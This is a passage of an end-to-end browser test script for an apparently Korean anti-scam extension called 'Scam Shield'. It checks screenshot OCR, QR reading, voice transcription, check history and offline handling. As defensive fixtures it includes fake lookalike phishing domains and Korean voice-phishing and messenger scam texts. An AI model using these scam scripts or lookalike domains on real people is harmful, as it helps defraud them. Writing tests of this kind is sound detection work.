    readText = (await evaluate(filePage, "document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? ''")) ?? '';
  }
  check('사진 검사: 한글과 링크를 읽음', readText.includes('교통법규') && readText.includes('police-fine.top'), readText.replace(/\n/g, ' / '));
  const qrText = (await evaluate(filePage, "document.querySelector('.qr span')?.textContent")) ?? '';
  check('사진 검사: QR 주소를 읽음', qrText === 'https://naevr-login.localhost/', qrText);
  check('사진 검사: 누르기 전에는 검사하지 않음', (await evaluate(filePage, "document.querySelectorAll('.result').length")) === 0);
  await evaluate(filePage, "document.querySelector('.check-read').click()");
  let cards = [];
  for (let i = 0; i < 40 && cards.length < 2; i++) {
    await sleep(500);
    cards = (await evaluate(filePage, "[...document.querySelectorAll('.result')].map((c) => c.querySelector('.card-title').textContent + ' ' + c.querySelector('h2').textContent)")) ?? [];
  }
  check('사진 검사: 글과 QR 모두 경고', cards.length === 2 && cards.every((c) => !c.includes('못 찾았습니다')), `${cards.join(', ')} ${(await evaluate(filePage, "document.querySelector('.error')?.textContent")) ?? ''}`);
  if (process.env.E2E_SHOTS) {
    const im = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
    writeFileSync('e2e-image.png', Buffer.from(im.result.data, 'base64'));
  }

  // 팝업에 캡처를 붙여넣으면 사진 검사 화면으로 넘어가고, 두 장이면 이어서 읽음. 넘긴 사진은 남지 않음
  const paster = await open(`chrome-extension://${extId}/popup.html`);
  await sleep(800);
  await evaluate(
    paster,
    `(async () => {
      const blob = await (await fetch('data:image/png;base64,${captured.result.data}')).blob();
      const clipboardData = new DataTransfer();
      for (const n of ['캡처 2.png', '캡처 1.png']) clipboardData.items.add(new File([blob], n, { type: 'image/png' }));
      document.querySelector('textarea').dispatchEvent(new ClipboardEvent('paste', { bubbles: true, cancelable: true, clipboardData }));
    })()`,
  );
  let photoTab;
  for (let i = 0; i < 20 && !photoTab; i++) {
    await sleep(300);
    const all = (await send('Target.getTargets')).result.targetInfos;
    photoTab = all.find((t) => t.url.endsWith('/file.html') && !seenFiles.has(t.targetId));
  }
  const { result: joined } = await send('Target.attachToTarget', { targetId: photoTab?.targetId, flatten: true });
  let both = '';
  for (let i = 0; i < 80 && !both; i++) {
    await sleep(500);
    both = (await evaluate(joined.sessionId, "document.querySelector('#read-text')?.value ?? ''")) ?? '';
  }
  const stored = await evaluate(joined.sessionId, "chrome.storage.session.get('pastedPhotos').then((r) => Object.keys(r).length)");
  const shown = await evaluate(joined.sessionId, "document.querySelector('.picked .name').textContent + ' ' + document.querySelectorAll('.photos img').length");
  check('팝업에 캡처 붙여넣기: 두 장을 이어 읽고 남기지 않음', both.split('police-fine').length === 3 && stored === 0 && shown === '사진 2장 2', `${shown}, 남은 것 ${stored}`);
  if (process.env.E2E_SHOTS) {
    await light(joined.sessionId);
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, joined.sessionId);
    const s = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, joined.sessionId);
    writeFileSync('e2e-photos.png', Buffer.from(s.result.data, 'base64'));
  }

  // 여러 장 가운데 하나가 깨졌어도 나머지는 읽고, 뺀 사진의 이름을 알림
  const brokenPath = join(profile, '깨진 사진.png');
  writeFileSync(brokenPath, Buffer.from(captured.result.data, 'base64').subarray(0, 400));
  await send('DOM.setFileInputFiles', { files: [brokenPath, capturePath], nodeId: input2.nodeId }, filePage);
  let mixed = '';
  for (let i = 0; i < 80 && !mixed; i++) {
    await sleep(500);
    mixed = (await evaluate(filePage, "document.querySelector('.busy') ? '' : (document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? '')")) ?? '';
  }
  const skipped = await evaluate(filePage, "document.querySelector('.alert.notice')?.textContent + ' ' + document.querySelectorAll('.photos img').length");
  check('사진 여러 장: 깨진 사진만 빼고 읽음', mixed.includes('police-fine') && skipped.includes('깨진 사진.png') && skipped.endsWith(' 1'), skipped);

  // 옆으로 누운 사진도 돌려서 읽고, 글이 없는 사진은 오래 붙들지 않음
  await evaluate(chat, "document.querySelector('svg').remove(); document.documentElement.style.cssText = 'width:420px;height:420px;transform:rotate(90deg)'");
  await sleep(300);
  const side = await send('Page.captureScreenshot', { format: 'png' }, chat);
  // 스크롤 막대의 화살표도 글자로 읽히므로 숨김
  await evaluate(chat, "document.documentElement.style.overflow = 'hidden'; document.body.innerHTML = '<div style=\"width:420px;height:420px;background:radial-gradient(circle at 30% 40%,#8ab,#264 40%,#ca7)\"></div>'");
  const scenery = await send('Page.captureScreenshot', { format: 'png' }, chat);
  const readPhoto = async (name, shot) => {
    const path = join(profile, name);
    writeFileSync(path, Buffer.from(shot.result.data, 'base64'));
    const started = Date.now();
    await send('DOM.setFileInputFiles', { files: [path], nodeId: input2.nodeId }, filePage);
    await sleep(300);
    let text = null;
    for (let i = 0; i < 160 && text === null; i++) {
      await sleep(250);
      text = await evaluate(filePage, "document.querySelector('.busy') ? null : (document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? null)");
    }
    if (text === null) {
      console.log('화면:', await evaluate(filePage, "document.querySelector('main')?.innerText ?? document.body.innerText"));
    }
    return [text ?? '끝나지 않음', ((Date.now() - started) / 1000).toFixed(1)];
  };
  const [sideText, sideTook] = await readPhoto('누운 사진.png', side);
  check('사진 검사: 옆으로 누운 사진도 읽음', sideText.includes('교통법규') && sideText.includes('police-fine'), `${sideTook}초 ${sideText.replace(/\n/g, ' / ')}`);
  await evaluate(chat, "document.body.innerHTML = '<svg width=\"420\" height=\"420\"><filter id=\"n\"><feTurbulence type=\"fractalNoise\" baseFrequency=\".08\" numOctaves=\"4\"/><feColorMatrix values=\"6 0 0 0 -2.5 0 6 0 0 -2.5 0 0 6 0 -2.5 0 0 0 0 1\"/></filter><rect width=\"420\" height=\"420\" filter=\"url(#n)\"/></svg>'");
  const busyPhoto = await send('Page.captureScreenshot', { format: 'png' }, chat);
  const [emptyText, emptyTook] = await readPhoto('풍경.png', scenery);
  const [grainText, grainTook] = await readPhoto('무늬.png', busyPhoto);
  // 조각만 읽고 글이 아님을 알아채야 함. 전체를 읽으면 30초가 넘음
  check('사진 검사: 무늬뿐인 사진은 오래 붙들지 않음', grainText === '' && grainTook < 20, `${grainTook}초 ${grainText.slice(0, 40).replace(/\n/g, ' / ')}`);
  check('사진 검사: 글이 없는 사진은 금방 끝남', emptyText !== '끝나지 않음' && emptyTook < 10, `${emptyTook}초 ${emptyText.slice(0, 60)}`);

  // 진짜 QR 옆에 가짜를 붙여 둔 사진
  const twoQr = [REAL_QR, QR_ROWS].map((rows) => `<svg width="190" height="190" viewBox="-4 -4 ${rows.length + 8} ${rows.length + 8}" shape-rendering="crispEdges" style="background:#fff">${qrRects(rows)}</svg>`).join('');
  await evaluate(chat, `document.body.innerHTML = ${JSON.stringify(twoQr)}; document.body.style.cssText = 'margin:0;background:#fff'; document.documentElement.style.transform = 'none'`);
  await readPhoto('두 QR.png', await send('Page.captureScreenshot', { format: 'png' }, chat));
  await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 420, deviceScaleFactor: 1, mobile: false }, filePage); // 결과가 화면보다 긴 작은 창
  const qrSeen = await evaluate(filePage, "[...document.querySelectorAll('.qr span')].map((s) => s.textContent).sort().join(' ')");
  await evaluate(filePage, "document.querySelector('.check-read').click()");
  const qrCards = await until(() => evaluate(filePage, "[...document.querySelectorAll('.result')].map((c) => c.querySelector('.card-title').textContent + ' ' + c.querySelector('h2').textContent)"), (v) => v?.length === 2);
  check('사진 검사: QR 코드가 여러 개면 모두 검사', qrSeen === 'https://naevr-login.localhost/ https://naver.com' && qrCards.length === 2 && /조심|의심/.test(qrCards[0]) && /공식/.test(qrCards[1]), `${qrSeen} → ${qrCards.join(', ')}`);

  await sleep(1200);
  const seenTop = await evaluate(filePage, "(() => { const r = document.querySelector('.results .count').getBoundingClientRect(), h = document.querySelector('.result h2').getBoundingClientRect(); return [r.top, h.bottom, innerHeight].map(Math.round).join() })()");
  const [countTop, titleEnd, tall] = seenTop.split(',').map(Number);
  check('검사 결과: 작은 화면에서도 판정이 잘리지 않음', countTop >= 0 && titleEnd <= tall, seenTop);
  const opened1 = await evaluate(filePage, "(async () => { const d = document.querySelector('.result .why'); d.scrollIntoView({ block: 'end' }); d.querySelector('summary').click(); await new Promise((r) => setTimeout(r, 500)); return [d.open, Math.round(d.getBoundingClientRect().bottom), innerHeight].join() })()");
  check('이유 펼치기: 펼친 내용이 화면 안에 들어옴', opened1.startsWith('true') && Number(opened1.split(',')[1]) <= 421, opened1);
  await send('Emulation.clearDeviceMetricsOverride', {}, filePage);

  // 사진 위의 번호가 목록의 번호와 같은 QR을 가리켜야 함 (진짜가 왼쪽)
  const qrNumbers = await evaluate(filePage, "[[...document.querySelectorAll('.mark')].sort((a, b) => a.getBoundingClientRect().x - b.getBoundingClientRect().x).map((m) => m.textContent).join(), ...[...document.querySelectorAll('.qr')].map((q) => q.innerText.replace(/\\s+/g, ' '))].join(' | ')");
  check('사진 검사: QR 번호가 사진과 목록에서 같음', qrNumbers === '1,2 | 1번 QR 코드 내용 https://naver.com | 2번 QR 코드 내용 https://naevr-login.localhost/' && qrCards[0]?.startsWith('2번'), qrNumbers);

  // 오래 걸리는 사진(잔글씨가 빽빽한 문서)은 멈추고 직접 적을 수 있음
  await evaluate(chat, "document.body.innerHTML = '<div style=\"background:#fff;color:#111;font:9px/1.15 sans-serif;word-break:break-all\">' + '고객님의 계좌가 범죄에 연루되어 조사가 필요합니다. 아래 안내에 따라 안전계좌로 이체하시기 바랍니다. '.repeat(90) + '</div>'");
  const longPhoto = await send('Page.captureScreenshot', { format: 'png' }, chat);
  const grainPath = join(profile, '긴 문서.png');
  writeFileSync(grainPath, Buffer.from(longPhoto.result.data, 'base64'));
  const { result: stopDoc } = await send('DOM.getDocument', {}, filePage);
  const { result: stopInput } = await send('DOM.querySelector', { nodeId: stopDoc.root.nodeId, selector: 'input[type=file]' }, filePage);
  // PC 속도에 따라 10초 안에 끝나기도 하므로 안내가 뜨는 때(entrypoints/file SLOW_AFTER)를 앞당김
  await evaluate(filePage, "(() => { const wait = window.setTimeout; window.setTimeout = (run, ms, ...rest) => wait(run, ms === 10000 ? 500 : ms, ...rest); })()");
  await send('DOM.setFileInputFiles', { files: [grainPath], nodeId: stopInput.nodeId }, filePage);
  let titleWhile = '';
  for (let i = 0; i < 40 && !titleWhile; i++) {
    await sleep(200);
    titleWhile = await evaluate(filePage, `document.querySelector('.busy button') && document.title.includes('읽는 중') ? document.title : ''`);
  }
  // 오래 걸리면 기다리지 않아도 된다는 안내가 붙음
  const slowNote = await until(() => evaluate(filePage, "document.querySelector('.slow')?.textContent ?? ''"), Boolean, 60);
  if (process.env.E2E_SHOTS) {
    const s = await send('Page.captureScreenshot', { format: 'png' }, filePage);
    writeFileSync('e2e-photo-slow.png', Buffer.from(s.result.data, 'base64'));
  }
  await evaluate(filePage, "document.querySelector('.busy button')?.focus(); document.querySelector('.busy button')?.click()");
  await sleep(400);
  const stoppedAt = await evaluate(filePage, "[!document.querySelector('.busy, .error'), document.activeElement?.id, document.querySelector('#read-note')?.textContent.includes('멈췄습니다'), document.title].join()");
  await sleep(1500);
  const stays = await evaluate(filePage, "!document.querySelector('.busy, .error')");
  const noteGone = await evaluate(filePage, "!document.querySelector('.slow')");
  check('사진 검사: 오래 걸리면 다른 길을 알려 줌', slowNote.includes('그만 읽기') && noteGone, `${slowNote} → ${noteGone}`);
  check('사진 검사: 읽기를 멈추고 직접 적을 수 있음', titleWhile !== '' && stoppedAt === 'true,read-text,true,다 읽었습니다 - Scam Shield' && stays, `${titleWhile} → ${stoppedAt}`);

  // 녹음 검사: 누르기 전에는 아무것도 내려받지 않음
  const wavPath = SPEECH_WAV || join(profile, '통화.wav');
  if (!SPEECH_WAV) writeFileSync(wavPath, Buffer.from('RIFF0000WAVE'));
  const { result: doc3 } = await send('DOM.getDocument', {}, filePage);
  const { result: input3 } = await send('DOM.querySelector', { nodeId: doc3.root.nodeId, selector: 'input[type=file]' }, filePage);
  await send('DOM.setFileInputFiles', { files: [wavPath], nodeId: input3.nodeId }, filePage);
  await sleep(1500);
  const ask = await evaluate(filePage, "(document.querySelector('.listen')?.textContent ?? '') + '|' + crossOriginIsolated");
  const saved = await evaluate(filePage, "caches.keys().then((k) => k.length)");
  check('녹음 검사: 내려받기 전에 먼저 물어봄', ask.includes('내려받고') && ask.endsWith('true') && saved === 0, ask);
  if (SPEECH_WAV) {
    if (process.env.E2E_SHOTS) {
      const a = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
      writeFileSync('e2e-voice-ask.png', Buffer.from(a.result.data, 'base64'));
    }
    // 취소는 오류로 보이지 않고, 다시 누를 수 있게 버튼으로 돌아옴
    await evaluate(filePage, "document.querySelector('.listen').focus(); document.querySelector('.listen').click()");
    await sleep(250);
    const onCancel = await evaluate(filePage, "document.activeElement?.textContent === '취소' && !!document.activeElement.closest('.panel')");
    const asks = "!window.dispatchEvent(new Event('beforeunload', { cancelable: true }))";
    const asksWhile = await evaluate(filePage, asks);
    await evaluate(filePage, "document.querySelector('.busy button')?.click()");
    let backToStart = false;
    for (let i = 0; i < 20 && !backToStart; i++) {
      await sleep(200);
      backToStart = await evaluate(filePage, "document.activeElement?.matches('.listen') && !document.querySelector('.error, .busy')");
    }
    check('녹음 검사: 취소하면 시작 버튼으로 돌아옴', onCancel && backToStart, `${onCancel} ${backToStart}`);
    check('녹음 검사: 받아쓰는 동안만 탭을 닫기 전에 물음', asksWhile && !(await evaluate(filePage, asks)), `${asksWhile}`);
    const started = Date.now();
    await evaluate(filePage, "document.querySelector('.listen').click()");
    let heard = '';
    for (let i = 0; i < 180 && !heard; i++) {
      await sleep(500);
      heard = (await evaluate(filePage, "document.querySelector('.error')?.textContent ?? document.querySelector('#read-text')?.value ?? ''")) ?? '';
    }
    check('녹음 검사: 받아쓰기', heard.includes('계좌'), `${Math.round((Date.now() - started) / 1000)}초, ${heard}`);
    await evaluate(filePage, "document.querySelector('.check-read')?.click()");
    let voice = '';
    for (let i = 0; i < 40 && !voice; i++) {
      await sleep(500);
      voice = (await evaluate(filePage, "document.querySelector('.result h2')?.textContent ?? ''")) ?? '';
    }
    check('녹음 검사: 보이스피싱 경고', /사기가 의심|조심하세요/.test(voice), voice);
    if (process.env.E2E_SHOTS) {
      const vs = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
      writeFileSync('e2e-voice.png', Buffer.from(vs.result.data, 'base64'));
    }
  }

  const history = await evaluate(popup, "chrome.storage.local.get('history').then((r) => r.history ?? [])");
  const kinds = (history ?? []).map((h) => `${h.kind}:${h.label}`);
  check(
    '검사 기록 (URL은 호스트만)',
    kinds.some((k) => k === 'url:naevr-login.localhost') && kinds.some((k) => k.startsWith('text:')),
    kinds.join(', '),
  );
  const again3 = (history ?? []).filter((h) => h.kind === 'url' && h.label === 'naevr-login.localhost' && h.risk === 'caution');
  check(
    '검사 기록: 되풀이된 사이트는 한 줄, 링크는 따로',
    again3.length === 1 && again3[0].times > 1 && kinds.includes('link:naver.com.login-check.top') && history.some((h) => h.kind === 'link' && h.label === 'bit.ly' && h.unchecked),
    `${again3.length}줄 ${again3[0]?.times}번, ${kinds.filter((k) => k.startsWith('link')).join()}`,
  );
  const pressInPopup = async (label) => {
    await evaluate(popup, `[...document.querySelectorAll('button')].find((b) => b.textContent === '${label}').click()`);
    await sleep(300);
    return evaluate(popup, "chrome.storage.local.get('history').then((r) => (r.history ?? []).length)");
  };
  await send('Page.reload', {}, popup);
  await sleep(800);
  await pressInPopup('기록');
  const detail = await evaluate(
    popup,
    `(() => {
      const d = [...document.querySelectorAll('.history details')].find((x) => x.textContent.includes('.apk'));
      const before = d.querySelector('.detail').checkVisibility();
      d.querySelector('summary').click();
      d.scrollIntoView({ block: 'center' });
      return [before, d.querySelector('.detail').checkVisibility(), d.querySelectorAll('.points li').length > 0].join();
    })()`,
  );
  if (process.env.E2E_SHOTS) {
    await light(popup);
    await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, popup);
    const s = await send('Page.captureScreenshot', { format: 'png' }, popup);
    writeFileSync('e2e-popup-detail.png', Buffer.from(s.result.data, 'base64'));
  }
  if (process.env.E2E_SHOTS) {
    for (const [i, theme] of ['light', 'dark'].entries()) {
      await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: theme }] }, popup);
      await evaluate(popup, "[...document.querySelectorAll('.history li')].find((x) => x.textContent.includes('bit.ly')).scrollIntoView({ block: 'center' })");
      await sleep(300);
      const s = await send('Page.captureScreenshot', { format: 'png' }, popup);
      writeFileSync(`e2e-popup-kinds-${i}.png`, Buffer.from(s.result.data, 'base64'));
    }
    await light(popup);
  }
  check('검사 기록: 누르면 이유까지 펼쳐짐', detail === 'false,true,true', detail);
  const told2 = await evaluate(
    popup,
    `(() => {
      const row = (word) => [...document.querySelectorAll('.history > li')].find((x) => x.querySelector('.label').textContent.includes(word))?.textContent ?? '';
      return [row('bit.ly').includes('어디로 가는지 알 수 없습니다') && row('bit.ly').includes('짧게 줄인 주소'), row('naevr-login.localhost').includes('이미 돈이나'), !row('bit.ly').includes('이미 돈이나')].join();
    })()`,
  );
  check('검사 기록: 결과 창과 같은 말로 남고, 위험한 기록에서 피해 안내로 갈 수 있음', told2 === 'true,true,true', told2);
  // 하나만 지우고 되돌리면 원래 자리로 돌아옴
  const order = "[...document.querySelectorAll('.history > li .label')].map((x) => x.textContent).join('|')";
  const orderBefore = await evaluate(popup, order);
  await evaluate(popup, `(() => {
    const row = [...document.querySelectorAll('.history > li')].at(-3);
    row.querySelector('details').open = true;
    row.scrollIntoView({ block: 'center' });
    [...row.querySelectorAll('button')].find((b) => b.textContent === '이 기록 지우기').click();
  })()`);
  await sleep(500);
  const inView = await evaluate(popup, "(() => { const b = document.querySelector('#undo').getBoundingClientRect(); return b.top >= 0 && b.bottom <= innerHeight && document.querySelector('.history').getBoundingClientRect().top < 0; })()");
  const oneLess = await evaluate(popup, "document.querySelectorAll('.history > li').length + ' ' + document.querySelector('.undo')?.textContent + ' ' + document.activeElement?.id");
  await pressInPopup('되돌리기');
  const sameOrder = (await evaluate(popup, order)) === orderBefore;
  check('기록 하나만 지우고 되돌리기', oneLess === `${kinds.length - 1} 기록 1개를 지웠습니다되돌리기 undo` && sameOrder && inView, `${oneLess}, 순서 ${sameOrder}, 보임 ${inView}`);
  const emptied = await pressInPopup('모두 지우기');
  const restored = await pressInPopup('되돌리기');
  check('기록 지우고 되돌리기', emptied === 0 && restored === kinds.length, `${kinds.length}→${emptied}→${restored}`);
  // 누른 버튼이 사라져도 키보드 초점은 가까운 곳에 남음
  const keptFocus = await evaluate(popup, 'document.activeElement?.id');
  const trusting = await open('about:blank');
  await send('Page.navigate', { url: `chrome-extension://${extId}/popup.html` }, trusting);
  await sleep(700);
  const allowedBefore = await evaluate(
    trusting,
    `(async () => {
      const { settings } = await chrome.storage.local.get('settings');
      await chrome.storage.local.set({ settings: { ...settings, allowlist: ['a.example', 'b.example'] } });
      return settings?.allowlist ?? [];
    })()`,
  );
  await send('Page.reload', {}, trusting);
  await sleep(900);
  const trail = await evaluate(
    trusting,
    `(async () => {
      const wait = () => new Promise((r) => setTimeout(r, 400));
      document.getElementById('tab-settings').click();
      await wait();
      const out = [];
      for (const host of ['a.example', 'b.example']) {
        const b = document.querySelector('[aria-label="' + host + ' 해제"]');
        b.focus();
        b.click();
        await wait();
        out.push(document.activeElement.getAttribute('aria-label') ?? document.activeElement.id);
      }
      const { settings } = await chrome.storage.local.get('settings');
      await chrome.storage.local.set({ settings: { ...settings, allowlist: ${JSON.stringify(allowedBefore)} } });
      return out.join();
    })()`,
  );
  // 긴 주소도 사이트의 진짜 이름은 잘리지 않음 (앞부분만 보이면 네이버로 읽힘)
  const longName = 'www.naver.com.customer-verification-center.account-check.example-shop.co.kr';
  await evaluate(
    trusting,
    `chrome.storage.local.get('settings').then(({ settings }) => chrome.storage.local.set({ settings: { ...settings, allowlist: ['${longName}'] } }))`,
  );
  await send('Page.reload', {}, trusting);
  await sleep(900);
  await evaluate(trusting, "document.getElementById('tab-settings').click()");
  await sleep(300);
  const whole = await evaluate(
    trusting,
    `(() => {
      const row = document.querySelector('#panel-settings .host-line');
      const [front, name] = row.children;
      const inside = name.getBoundingClientRect().right <= row.getBoundingClientRect().right + 1;
      return [name.textContent, name.scrollWidth <= name.clientWidth + 1 && inside, front.scrollWidth > front.clientWidth, row.textContent === '${longName}'].join();
    })()`,
  );
  check('긴 주소: 앞부분만 줄이고 진짜 이름은 남김', whole === 'example-shop.co.kr,true,true,true', whole);
  await evaluate(
    trusting,
    `chrome.storage.local.get('settings').then(({ settings }) => chrome.storage.local.set({ settings: { ...settings, allowlist: ${JSON.stringify(allowedBefore)} } }))`,
  );
  // 실제 팝업: 확대해서 쓰면 크롬이 600px보다 낮게 띄움. 머리는 남고 내용만 스크롤돼야 함
  const trustingId = await evaluate(trusting, 'chrome.tabs.getCurrent().then((t) => t.id)');
  await evaluate(options, `chrome.tabs.setZoom(${trustingId}, 1.5)`);
  const seen = (await send('Target.getTargets')).result.targetInfos.map((t) => t.targetId);
  await evaluate(options, 'chrome.windows.getAll().then((w) => chrome.action.openPopup({ windowId: w[0].id })).catch(() => {})');
  let real;
  for (let i = 0; i < 20 && !real; i++) {
    await sleep(250);
    real = (await send('Target.getTargets')).result.targetInfos.find((t) => !seen.includes(t.targetId) && t.url.endsWith('/popup.html'));
  }
  let room = '팝업이 열리지 않음';
  if (real) {
    const { result: joined } = await send('Target.attachToTarget', { targetId: real.targetId, flatten: true });
    for (let i = 0; i < 20 && !room.startsWith('true,true'); i++) {
      await sleep(250);
      room = await evaluate(
        joined.sessionId,
        `(() => {
          const page = document.documentElement;
          const panel = document.querySelector('.view:not([hidden])');
          return [page.scrollHeight <= innerHeight + 1 && page.scrollWidth <= innerWidth, panel?.clientHeight > 150, innerWidth, innerHeight].join();
        })()`,
      ) ?? '';
    }
    await send('Target.closeTarget', { targetId: real.targetId });
  }
  await evaluate(options, `chrome.tabs.setZoom(${trustingId}, 1)`);
  check('확대한 팝업: 스크롤이 한 겹', room.startsWith('true,true'), room);
  // 서버는 주소를 2,048자까지 받음. 뒤에 긴 꼬리를 붙인 가짜 사이트도 검사돼야 함
  const tail = await evaluate(
    options,
    "chrome.runtime.sendMessage({ type: 'check-url', url: 'http://naevr.com/?q=' + 'a'.repeat(4000), localSignals: [] }).then((r) => `${r.ok} ${r.data?.risk ?? r.error}`)",
  );
  check('아주 긴 주소도 서버가 검사함', /^true (caution|high)$/.test(tail), tail);
  check('버튼이 사라져도 키보드 초점이 남음', keptFocus === 'tab-history' && trail === 'b.example 해제,tab-settings', `${keptFocus} ${trail}`);
  if (process.env.E2E_SHOTS) {
    // 화면 확인용: 팝업의 세 화면
    await send('Page.reload', {}, popup);
    await sleep(800);
    await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, popup);
    for (const tab of ['check', 'history', 'settings']) {
      await evaluate(popup, `document.getElementById('tab-${tab}')?.click()`);
      await sleep(100);
      const p = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
      writeFileSync(`e2e-popup-${tab}.png`, Buffer.from(p.result.data, 'base64'));
    }

    // 디자인 확인용: 안전한 메시지 결과를 큰 글씨 모드로
    await evaluate(popup, "chrome.storage.local.get('settings').then((r) => chrome.storage.local.set({ settings: { ...r.settings, largeText: true } }))");
    await send('Page.reload', {}, popup);
    await sleep(800);
    await evaluate(
      popup,
      `(() => {
        const ta = document.querySelector('textarea');
        Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set.call(ta, '엄마 오늘 저녁 7시에 들어갈게 밥 먹고 갈게');
        ta.dispatchEvent(new Event('input', { bubbles: true }));
      })()`,
    );
    await sleep(300);
    await evaluate(popup, "[...document.querySelectorAll('button')].find(b => b.textContent.includes('사기인지 검사')).click()");
    for (let i = 0; i < 30; i++) {
      await sleep(500);
      if (await evaluate(popup, "!!document.querySelector('.result h2')")) break;
    }
    const big = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-large-low.png', Buffer.from(big.result.data, 'base64'));

    // 어두운 화면의 경고창
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, site);
    await sleep(200);
    const wd = await send('Page.captureScreenshot', { format: 'png' }, site);
    writeFileSync('e2e-warning-dark.png', Buffer.from(wd.result.data, 'base64'));
  }

  // 연결이 끊긴 상황: 까닭을 알려 주고, 다시 이어지면 고르지 않고 다시 시도할 수 있음
  const { targetInfos } = (await send('Target.getTargets')).result;
  const worker = targetInfos.find((t) => t.type === 'service_worker' && t.url.includes(extId));
  const { result: attached } = await send('Target.attachToTarget', { targetId: worker?.targetId, flatten: true });
  const offline = (on) =>
    send('Network.emulateNetworkConditions', { offline: on, latency: 0, downloadThroughput: -1, uploadThroughput: -1 }, attached.sessionId);
  await send('Network.enable', {}, attached.sessionId);
  await offline(true);
  const cut = await open(`chrome-extension://${extId}/file.html`);
  await sleep(600);
  // 점선 칸 밖(화면 제목)에 놓아도 받음
  const caught = await evaluate(
    cut,
    `(() => {
      const dt = new DataTransfer();
      dt.items.add(new File(['회의는 3시입니다'], '회의록.txt'));
      const e = new DragEvent('drop', { bubbles: true, cancelable: true, dataTransfer: dt });
      document.querySelector('h1').dispatchEvent(e);
      return e.defaultPrevented;
    })()`,
  );
  await sleep(900);
  const cutText = await evaluate(cut, "document.querySelector('.alert.error')?.textContent ?? ''");
  if (process.env.E2E_SHOTS) {
    await light(cut);
    await send('Emulation.setDeviceMetricsOverride', { width: 760, height: 600, deviceScaleFactor: 1, mobile: false }, cut);
    const s = await send('Page.captureScreenshot', { format: 'png' }, cut);
    writeFileSync('e2e-offline.png', Buffer.from(s.result.data, 'base64'));
  }
  await offline(false);
  await evaluate(cut, "document.querySelector('.retry')?.click()");
  let recovered;
  for (let i = 0; i < 20 && !recovered; i++) {
    await sleep(300);
    recovered = await evaluate(cut, "document.querySelector('.result h2')?.textContent");
  }
  check('파일 검사: 점선 칸 밖에 놓아도 받음', caught === true);
  check('연결이 끊기면 까닭을 알리고 다시 시도할 수 있음', /연결/.test(cutText) && Boolean(recovered), `${cutText} → ${recovered}`);

  // 서버가 느린 상황(답까지 6초): 로컬 규칙으로 먼저 경고하고, 답이 온 뒤에도 경고가 하나 남음
  await send('Network.emulateNetworkConditions', { offline: false, latency: 6000, downloadThroughput: -1, uploadThroughput: -1 }, attached.sessionId);
  const slowSite = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  const began = Date.now();
  while (Date.now() - began < 9000 && !(await windowOpen(slowSite))) await sleep(200);
  const waited = Date.now() - began;
  await sleep(Math.max(0, 8500 - waited));
  const still = await windowOpen(slowSite);
  await pressInWindow(slowSite, ''); // ×
  await offline(false);
  check('서버가 느려도 먼저 경고', waited < 5000 && still && !(await windowOpen(slowSite)), `${(waited / 1000).toFixed(1)}초, ${still}`);

  // 페이지에 확장이 붙어 우클릭 검사 창을 띄울 수 있을 때까지 기다림. PC가 바쁘면 정해 둔 시간으로는 모자람
  const lastTabReady = async () => {
    const id = await evaluate(options, 'chrome.tabs.query({}).then((ts) => Math.max(...ts.map((t) => t.id)))');
    for (let i = 0; i < 60; i++) {
      if (await evaluate(options, `chrome.tabs.sendMessage(${id}, { type: 'ready?' }).then(() => true, (e) => !/Receiving end/.test(e.message))`)) break;
      await sleep(200);
    }
    return id;
  };

  const strictSeen = [];
  for (const path of ['/strict/page', '/strict/frames']) {
    const tab = await open(`http://flower-shop.localhost:${PAGE_PORT}${path}`);
    const tabId = await lastTabReady();
    await evaluate(bg, `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-selection', selectionText: '엄마 나 폰 고장나서 친구 폰으로 연락해. 급하게 100만 원만 이 계좌로 보내줘' }, { id: ${tabId} })`);
    let said = '';
    for (let i = 0; i < 40 && !said.includes('위험 점수'); i++) {
      await sleep(300);
      said = await windowText(tab);
    }
    // 글만 있고 모양이 빠지지 않았는지: 창이 화면에 떠 있고 제목 줄이 위험 색임
    const { result } = await send('DOM.getDocument', { depth: -1, pierce: true }, tab);
    const find = (n) =>
      (n.attributes ?? []).some((a) => a.startsWith('window result tone')) ? n : [...(n.children ?? []), ...(n.shadowRoots ?? [])].reduce((hit, c) => hit ?? find(c), undefined);
    const box = find(result.root);
    let look = '';
    if (box) {
      const { result: node } = await send('DOM.resolveNode', { backendNodeId: box.backendNodeId }, tab);
      const fn = "function () { const r = this.getBoundingClientRect(); const s = getComputedStyle(this.querySelector('.head')); return [r.width > 250 && r.height > 150 && r.top >= 0 && r.right <= innerWidth, s.backgroundColor, !!this.querySelector('svg')].join(' '); }";
      look = (await send('Runtime.callFunctionOn', { objectId: node.object.objectId, functionDeclaration: fn, returnByValue: true }, tab)).result.result.value;
    }
    if (process.env.E2E_SHOTS) {
      const s = await send('Page.captureScreenshot', { format: 'png' }, tab);
      writeFileSync(`e2e-strict-${strictSeen.length}.png`, Buffer.from(s.result.data, 'base64'));
    }
    strictSeen.push(`${path} ${said.includes('위험 점수')} ${look}`);
  }
  check('우클릭 검사: 보안 정책이 엄격한 페이지와 틀로 나뉜 페이지', strictSeen.every((s) => / true true rgb\((?!0, 0, 0)/.test(s) && s.endsWith('true')), strictSeen.join(' | '));

  // 연결이 끊긴 채 우클릭 검사: 오류 창의 '다시 검사'로 이어서 결과를 봄
